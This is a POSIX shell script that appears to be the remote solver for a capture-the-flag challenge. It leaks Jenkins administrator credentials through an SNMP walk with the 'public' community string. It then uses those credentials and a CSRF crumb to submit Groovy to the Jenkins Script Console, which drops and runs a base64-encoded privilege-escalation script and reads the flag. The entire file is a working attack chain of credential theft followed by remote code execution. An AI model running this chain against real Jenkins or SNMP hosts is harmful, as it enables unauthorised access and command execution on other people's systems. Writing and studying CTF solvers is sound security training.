#!/bin/sh
# Full remote solve through the instancer's tcp-ssl endpoints, as a player sees them.
# Usage: remote.sh SNMP_HOST:PORT GATEWAY_HOST:PORT
# Needs socat, snmpwalk (net-snmp), curl, base64.
set -eu

snmp=${1:?usage: remote.sh SNMP_HOST:PORT GATEWAY_HOST:PORT}
gateway=${2:?usage: remote.sh SNMP_HOST:PORT GATEWAY_HOST:PORT}
here=$(cd "$(dirname "$0")" && pwd)
local_port=${LOCAL_SNMP_PORT:-11161}
cookie_jar=$(mktemp)

socat "TCP-LISTEN:$local_port,bind=127.0.0.1,fork,reuseaddr" "OPENSSL:$snmp,verify=0" &
socat_pid=$!
trap 'kill $socat_pid 2>/dev/null; rm -f "$cookie_jar"' EXIT
sleep 1

# 1. SNMP over TCP leaks the Jenkins vhost and administrator credentials
walk=$(snmpwalk -v2c -c public -t 5 -r 1 "tcp:127.0.0.1:$local_port" .1.3.6.1.4.1.8072.1.3.2)
jenkins_host=$(printf '%s\n' "$walk" | sed -n 's/.*JENKINS_HOST=//p' | tr -d '"' | tail -n 1)
jenkins_user=$(printf '%s\n' "$walk" | sed -n 's/.*JENKINS_USER=//p' | tr -d '"' | tail -n 1)
jenkins_pass=$(printf '%s\n' "$walk" | sed -n 's/.*JENKINS_PASS=//p' | tr -d '"' | tail -n 1)
[ -n "$jenkins_host" ] && [ -n "$jenkins_user" ] && [ -n "$jenkins_pass" ]
echo "[+] SNMP: $jenkins_user @ $jenkins_host"

# 2. The gateway routes on the Host header; TLS SNI still selects our instance
url="https://$gateway"
attempt=0
while ! crumb_json=$(curl -kfsS --max-time 5 -c "$cookie_jar" -u "$jenkins_user:$jenkins_pass" \
    -H "Host: $jenkins_host" "$url/crumbIssuer/api/json" 2>/dev/null); do
    attempt=$((attempt + 1))
    [ "$attempt" -lt 120 ] || { echo "[-] Jenkins did not become ready" >&2; exit 1; }
    sleep 1
done
crumb_field=$(printf '%s' "$crumb_json" | sed -n 's/.*"crumbRequestField":"\([^"]*\)".*/\1/p')
crumb=$(printf '%s' "$crumb_json" | sed -n 's/.*"crumb":"\([^"]*\)".*/\1/p')
echo "[+] Jenkins login works"

# 3. Script Console runs as builder; drop the intended privesc there and read the flag
payload=$(base64 < "$here/solve.sh" | tr -d '\n')
groovy="def f = new File('/tmp/s.sh'); f.bytes = '$payload'.decodeBase64(); \
def p = ['/bin/sh','-c','id; sh /tmp/s.sh 2>&1; cat /tmp/flag.txt'].execute(); \
p.waitForOrKill(60000); println(p.text)"
curl -kfsS --max-time 90 -u "$jenkins_user:$jenkins_pass" -H "Host: $jenkins_host" \
    -b "$cookie_jar" -H "$crumb_field: $crumb" --data-urlencode "script=$groovy" \
    "$url/scriptText"
